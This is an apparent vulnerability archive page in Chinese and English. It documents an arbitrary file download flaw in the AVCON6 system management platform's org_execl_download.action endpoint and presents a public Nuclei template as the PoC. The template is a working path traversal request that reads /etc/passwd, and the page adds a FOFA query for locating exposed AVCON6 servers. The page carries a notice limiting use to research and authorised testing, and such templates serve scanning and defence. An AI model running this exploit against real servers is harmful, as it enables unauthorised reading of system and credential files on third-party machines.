---
title: 'avcon6-execl-lfi: AVCON6 org_execl_download.action - Arbitrary File Download'
cve: ''
severity: 高危
type: ''
vendor: ''
product: AVCON6 execl
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/avcon6-execl-lfi.yaml
biupoc_url: https://poc.biu.life/ti/UgC-n0eu2rL1p3IH__xbGLSOluZ1A43YEwK8cG1J5oQW3jzoG7_d_JvIWectWQ4NjMWGe_ACLbfDimoB4ty6X3YFm_1KGn4DtjzmRRb94C7giEbGusJThofxTys
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/AVCON6-%E7%B3%BB%E7%BB%9F%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0-org_execl_download.action-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.md
- https://zhuanlan.zhihu.com/p/626215120
- https://www.ddpoc.com/DVB-2021-3194.html
- https://qkl.seebug.org/vuldb/ssvid-92037
- https://github.com/emadshanab/goby-poc/blob/main/AVCON6_org_execl_download.action_file_down.json
- https://qkl.seebug.org/category/arbitrary-file-download?page=2
- https://github.com/HimmelAward/Goby_POC/blob/main/README.md
---

# avcon6-execl-lfi: AVCON6 org_execl_download.action - Arbitrary File Download

> 数据来源：[BiuPoC](https://poc.biu.life/ti/UgC-n0eu2rL1p3IH__xbGLSOluZ1A43YEwK8cG1J5oQW3jzoG7_d_JvIWectWQ4NjMWGe_ACLbfDimoB4ty6X3YFm_1KGn4DtjzmRRb94C7giEbGusJThofxTys) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：AVCON6 execl
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Arbitrary File Download vulnerability in the org_execl_download.action of the AVCON6 system management platform, through which an attacker can download arbitrary files from the server

## PoC

```yaml
id: avcon6-execl-lfi

info:
  name: AVCON6 org_execl_download.action - Arbitrary File Download
  author: DhiyaneshDk
  severity: high
  description: |
    Arbitrary File Download vulnerability in the org_execl_download.action of the AVCON6 system management platform, through which an attacker can download arbitrary files from the server
  reference:
    - https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/AVCON6%20%E7%B3%BB%E7%BB%9F%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%20org_execl_download.action%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.md
  classification:
    cwe-id: CWE-23,CWE-73
  metadata:
    verified: true
    max-request: 1
    fofa-query: app="AVCON-6"
  tags: avcon6,lfi,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/org_execl_download.action?filename=../../../../../../../../../../../../../etc/passwd"

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - "root:.*:0:0:"

      - type: word
        part: header
        words:
          - "application/octet-stream"
          - "filename="
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a004730450221009ffed530ec7de34676bc57be3ee37e2e1d965e97b8063b79194571361c61e2d802204f3171d69f05af9e305360492c427a367a3a1e3b8b75a32d993d26a5bfdddba2:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_avcon6-execl-lfi-avcon6-org-execl-download-action-arbitrary-file-download.yaml`](../../pocs/2025/2025_avcon6-execl-lfi-avcon6-org-execl-download-action-arbitrary-file-download.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/avcon6-execl-lfi.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/AVCON6-%E7%B3%BB%E7%BB%9F%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0-org_execl_download.action-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.md
- https://zhuanlan.zhihu.com/p/626215120
- https://www.ddpoc.com/DVB-2021-3194.html
- https://qkl.seebug.org/vuldb/ssvid-92037
- https://github.com/emadshanab/goby-poc/blob/main/AVCON6_org_execl_download.action_file_down.json
- https://qkl.seebug.org/category/arbitrary-file-download?page=2
- https://github.com/HimmelAward/Goby_POC/blob/main/README.md
